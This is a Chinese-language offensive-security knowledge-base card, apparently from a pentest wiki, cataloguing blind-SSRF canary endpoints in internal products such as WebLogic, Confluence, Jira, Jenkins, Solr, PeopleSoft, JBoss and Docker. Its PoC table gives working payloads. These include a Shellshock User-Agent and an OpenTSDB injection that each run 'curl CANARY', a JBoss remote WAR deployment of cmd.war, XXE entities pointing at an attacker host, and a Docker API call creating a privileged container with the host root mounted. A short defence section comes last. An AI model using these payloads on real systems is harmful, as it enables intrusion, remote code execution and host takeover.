---
id: web-generic-ssrf-internal-service-canary-endpoint-catalog
title: 盲 SSRF 的 canary 端点库：用内网应用自带的 URL 抓取/XML 解析端点把命中转成出站回连
type: scenario
domain: web
path: web/generic/ssrf
technique: ssrf-canary-internal-service-endpoints
tags:
- ssrf
- blind-ssrf
- canary
- internal-service
- weblogic
- solr
- atlassian
- confluence
- jira
- jenkins
- hystrix
- w3-total-cache
- peoplesoft
- elasticsearch
- druid
- jboss
- shellshock
- struts2
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V952
  verified_at: '2026-11-18T04:46:34+08:00'
  notes: 已对照原文核对端点表：WebLogic UDDI、Confluence sharelinks/iconUri、Jira makeRequest、Jenkins、Hystrix、W3TC、Solr、PeopleSoft、JBoss、Struts2、Shellshock、ES/Druid、OpenTSDB、Docker 的端点/版本/CVE 均与原文一致；Druid/ES shutdown 已排除。目录卡（SSRF README 允许总览/目录），dedup 无同链重复；未执行 PoC。
url: /docs/web/generic/ssrf/web-generic-ssrf-internal-service-canary-endpoint-catalog/
draft: false
kb_aliases:
- SSRF canary 端点
- 内网服务 canary
- 盲 SSRF 命中验证
- 内部服务 SSRF 端点库
- WebLogic UDDI canary
- Atlassian iconUri canary
- Solr shards canary
---

## 一句话结论

盲 SSRF 进入内网后，优先找内部应用自带的"服务端拉取用户 URL"端点：它们既是服务指纹，也是能触发外连的 canary。用这些端点把入口 SSRF 的请求转成对攻击者 canary 的回连，就能验证"打中了什么服务、它能否出网"；其中 Solr、PeopleSoft、Jira makeRequest 等还能直接升级为回显读取、XXE 外带或 RCE。

## 原理

- 很多产品为了实现业务功能，必须由服务端去访问用户提供的 URL：OAuth 头像/图标抓取、Gadget 代理、Hystrix 流代理、SNS 订阅确认、Solr 分片查询与 XML 解析、UDDI 注册表查询、Jenkins 凭据创建、PeopleSoft XML 解析、JBoss 远程部署、Struts redirect、CGI 环境解析、Elasticsearch/Druid 状态接口等。
- 这些功能通常不校验目标是否为内网、也不限制协议或出站方向。攻击者若能访问到该服务（直接访问或经入口 SSRF），把其中的 URL 参数指向自己的 canary，服务端就会发起出站请求；canary 收到请求即证明该内部服务存在、入口 SSRF 可达、且该服务具备出网能力。
- canary 的价值不止于验证：它建立了"内网服务 → 攻击者"的双向通道。部分端点直接回显响应（Jira makeRequest、Solr、Docker API），可以直接读内网资源；部分端点本身就是 XXE/RCE（PeopleSoft、OpenTSDB、Jenkins）。
- 判定方式：优先看 canary 回连；没有出网时用半盲 oracle（状态码 200/500、错误页、响应长度、响应时间）判断端点是否存在、目标端口是否可达。

## 触发条件

- 入口 SSRF 可达目标内网，或攻击者已能直接访问内部服务。
- 目标产品暴露了下列端点且版本/功能符合；部分端点无需认证。
- 内部服务能出网到 canary（纯内网隔离时改用侧信道或回显端点）。

## 利用步骤

1. 对内网网段做端口扫描/指纹识别，按常见端口判断可能的产品（9200 Elasticsearch、8983 Solr、8080/8888 Druid、7001 WebLogic、8080/8443 Atlassian、9121 Redis exporter 等）。
2. 按下表向候选服务发送 canary payload；每次只改一个服务，避免日志混淆。
3. 观察 canary 的 DNS/HTTP 回连，或入口的状态码/错误/时延差异，确认命中并记录产品指纹。
4. 对能回显的端点直接读取内网响应；对 XXE/RCE 端点转入对应专题卡进一步利用。

## PoC

| 产品（常见端口） | Canary 端点与关键参数 | 版本/CVE | 说明 |
|---|---|---|---|
| WebLogic UDDI Explorer（80/443/7001/8888） | `POST /uddiexplorer/SearchPublicRegistries.jsp`，body `operator=http%3A%2F%2FCANARY&rdoSearch=name&txtSearchname=test&txtSearchkey=&txtSearchfor=&selfor=Business+location&btnSubmit=Search`；GET 同参数 | CVE-2014-4210 | 半盲 SSRF，错误/状态可判定；还支持 CRLF 注入，见关联卡 |
| Confluence（80/443/8080/8443） | `/rest/sharelinks/1.0/link?url=https://CANARY/` | 2016-11 及之前版本 | 分享链接预览抓取 |
| Confluence / Jira / Bamboo / Bitbucket / Crowd / Crucible / Fisheye | `/plugins/servlet/oauth/users/icon-uri?consumerUri=http://CANARY` | Confluence <6.1.3、Jira <7.3.5、Bamboo <6.0.0、Bitbucket <4.14.4、Crowd <2.11.2、Crucible/Fisheye <4.3.2；CVE-2017-9506 | OAuth consumer 图标抓取，未认证 |
| Jira（80/443/8080/8443） | `/plugins/servlet/gadgets/makeRequest?url=https://CANARY:443@example.com` | Jira <8.4.0；CVE-2019-8451 | gadget 代理；userinfo 混淆绕过校验，可回显部分响应 |
| Jenkins（80/443/8080/8888） | `/securityRealm/user/admin/descriptorByName/org.jenkinsci.plugins.github.config.GitHubTokenCredentialsCreator/createTokenByPassword?apiUrl=http://CANARY/%23&login=orange&password=tsai` | CVE-2018-1000600 | GitHub 凭据创建接口按 apiUrl 出站 |
| Hystrix Dashboard（80/443/8080） | `/proxy.stream?origin=http://CANARY/` | Spring Cloud Netflix 2.2.x <2.2.4、2.1.x <2.1.6；CVE-2020-5412 | 流代理端点直接转发请求 |
| W3 Total Cache（80/443） | `PUT /wp-content/plugins/w3-total-cache/pub/sns.php`，body `{"Type":"SubscriptionConfirmation","Message":"","SubscribeURL":"https://CANARY"}` | 0.9.2.6–0.9.3；CVE-2019-6715 | 必须 PUT；SNS 订阅确认抓取 SubscribeURL |
| W3 Total Cache（80/443） | `/wp-content/plugins/w3-total-cache/pub/minify.php?file=<base64(gzdeflate(URL+'#https://ajax.googleapis.com'))去掉=并转-_>.css` | 同上 | 文件参数解码后抓取内部 URL |
| Apache Solr（8983） | `/search?q=Apple&shards=http://CANARY/solr/collection/config%23`；`/solr/db/select?q=orange&shards=http://CANARY/solr/atom&qt=/select`；`/xxx?q=aaa%26shards=http://CANARY/solr` | 版本相关 | shards 参数让 Solr 请求分片地址 |
| Apache Solr（8983） | `/solr/gettingstarted/select?q={!xmlparser v='<!DOCTYPE a SYSTEM "http://CANARY/xxx"'><a></a>'}` | 2017 年 XXE | xmlparser 解析外部实体，可做 XXE canary |
| PeopleSoft（80/443） | `POST /PSIGW/HttpListeningConnector`，body 带 `<!ENTITY x SYSTEM "http://CANARY">`；`POST /PSIGW/PeopleSoftServiceListeningConnector`，body 带 `<!DOCTYPE a PUBLIC "-//B/A/EN" "http://CANARY">` | 版本相关 | XXE 外带，详见关联卡 |
| JBoss（80/443/8080/8443） | `/jmx-console/HtmlAdaptor?action=invokeOp&name=jboss.system:service=MainDeployer&methodIndex=17&arg0=http://CANARY/utils/cmd.war` | 老版本 JMX Console | 从 URL 部署 WAR，本身可 RCE，详见既有卡 |
| Apache Struts2（80/443/8080/8443） | 在任意已知 URL 后追加 `?redirect:${...ProcessBuilder...}` OGNL payload | S2-016 等老版本 | 表达式执行，可作 RCE canary，详见既有卡 |
| Shellshock CGI（80/443/8080） | `User-Agent: () { foo;}; echo Content-Type: text/plain ; echo ; curl CANARY` | Bash 4.3 前 | 需要可访问的 CGI 路径 |
| Elasticsearch（9200） | `GET /_cluster/health`、`/_cat/indices`、`/_cat/health` | 无认证默认部署 | 看是否 200，半盲判定 |
| Apache Druid（80/8080/8888/8082） | `/status/selfDiscovered/status`、`/druid/coordinator/v1/leader`、`/druid/coordinator/v1/metadata/datasources`、`/druid/indexer/v1/taskStatus` | 版本相关 | 看是否 200，半盲判定 |
| OpenTSDB（4242） | `/q?start=2016/04/13-10:21:00&ignore=2&m=sum:jmxdata.cpu&o=&yrange=[0:]&key=out%20right%20top&wxh=1900x770%60curl%20CANARY%60&style=linespoint&png` | 版本相关 | wxh 注入 Gnuplot 命令，详见关联卡 |
| Docker API（2375/2376） | `GET /containers/json`、`/secrets`、`/services`；`POST /containers/create?name=test`，body `{"Image":"alpine","Cmd":["/usr/bin/tail","-f","1234","/dev/null"],"Binds":["/:/mnt"],"Privileged":true}` | 未授权 TCP API | 特权容器挂载宿主根目录，详见既有 Docker 逃逸卡 |

> 说明：Druid/Elasticsearch 的关闭类接口属于拒绝服务，不纳入本卡；版本/端口仅为常见默认值，以实际指纹为准。

## 变体与关联

- 变体：把 canary 主机换为 DNSLog/Collaborator；对无出网的目标，用上表的回显端点（Jira makeRequest、Solr）直接读响应，或只用状态码/时延判定。
- 变体：同一产品不同版本端点可能下线（如 Confluence sharelinks 在新版本移除），以实际响应为准。
- 关联：[[web-generic-ssrf-blind-canary-sidechannel-internal-host-discovery]]——canary 方法论与侧信道。
- 关联：[[web-java-component-weblogic-uddi-searchpublicregistries-ssrf-crlf]]、[[web-generic-xxe-peoplesoft-psigw-listening-connectors]]、[[web-java-component-opentsdb-q-wxh-gnuplot-command-injection]]、[[web-generic-ssrf-gitlab-prometheus-redis-exporter-scrape-key-dump]]——表中端点的独立专题卡。
- 关联：[[web-java-component-jboss-jmx-console-addurl-war-deploy-rce]]、[[web-java-framework-struts2-s2-016-legacy-version-ognl-rce]]——JBoss/Struts2 的完整利用。
- 关联：[[web-generic-ssrf-gopher-fastcgi-fpm-auto-prepend]]、[[web-generic-ssrf-redis-inline-protocol-crlf]]——非 HTTP 的 gopher 链（Redis/FastCGI/MySQL/Memcache）。
- 边界：内部服务完全禁止出网且无回显时，本表只能用于服务指纹；产品升级/端点删除后 payload 失效。

## 检测与防御

- 检测：内网产品对攻击者域名/异常外部地址的出站请求；URL 参数中出现内网地址后紧跟外部回连；Solr/PeopleSoft 等解析器报错中带外部实体；WebLogic UDDI、Jenkins 等管理端点被外部请求。
- 防御：对用户可控 URL 做协议与目标 IP 校验（阻断私网/回环/链路本地）；统一出站代理与白名单；关闭不需要的预览、抓取、代理功能；XML 解析禁用 DOCTYPE/外部实体；管理端口只对管理网开放。
